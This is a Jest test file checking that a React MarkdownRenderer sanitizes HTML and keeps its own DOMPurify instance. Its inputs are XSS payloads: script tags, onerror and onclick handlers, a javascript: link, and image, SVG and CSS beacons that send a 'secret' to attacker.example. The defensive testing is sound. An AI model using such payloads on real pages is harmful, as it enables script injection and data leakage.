/**
 * @jest-environment jsdom
 */

import * as React from 'react';
import { render, screen } from '@testing-library/react';

jest.mock('marked', () => {
  const marked = Object.assign(jest.fn((content: string) => content), {
    setOptions: jest.fn()
  });
  return { marked };
});

import DOMPurify from 'dompurify';
import { MarkdownRenderer, sanitizeMarkdownHtml } from '@components/shared/MarkdownRenderer';

describe('MarkdownRenderer sanitization', () => {
  it('removes executable HTML, event handlers, inline styles, and image beacons', () => {
    render(
      <MarkdownRenderer content={[
        '<script>window.__pwned = true</script>',
        '<img src="https://attacker.example/beacon?secret=chapter" onerror="window.__pwned = true">',
        '<svg><image href="https://attacker.example/svg-beacon?secret=chapter"></image></svg>',
        '<p style="background:url(https://attacker.example/css-beacon)" onclick="window.__pwned = true">Safe prose</p>',
        '<a href="javascript:alert(1)">bad link</a>'
      ].join('')} />
    );

    expect(screen.getByText('Safe prose')).toBeTruthy();
    expect(document.querySelector('script')).toBeNull();
    expect(document.querySelector('img')).toBeNull();
    expect(document.querySelector('svg')).toBeNull();
    expect(document.querySelector('[onclick]')).toBeNull();
    expect(document.querySelector('[style]')).toBeNull();
    expect(document.querySelector('a')?.getAttribute('href')).toBeNull();
    expect(document.body.innerHTML).not.toContain('attacker.example');
  });

  it('sanitizes the parser-failure fallback instead of returning raw HTML', () => {
    expect(sanitizeMarkdownHtml('<script>alert(1)</script><strong>Kept</strong>'))
      .toBe('<strong>Kept</strong>');
  });
});

describe('the Markdown sanitizer\'s own instance (release review P3-3)', () => {
  it('is not reached by a hook another module adds to the default DOMPurify', () => {
    DOMPurify.addHook('afterSanitizeAttributes', (node) => {
      if (node instanceof Element) node.setAttribute('data-hooked', '1');
    });
    try {
      expect(DOMPurify.sanitize('<p>Alice</p>')).toContain('data-hooked');
      expect(sanitizeMarkdownHtml('<p>Alice</p>')).toBe('<p>Alice</p>');
    } finally {
      DOMPurify.removeAllHooks();
    }
  });
});
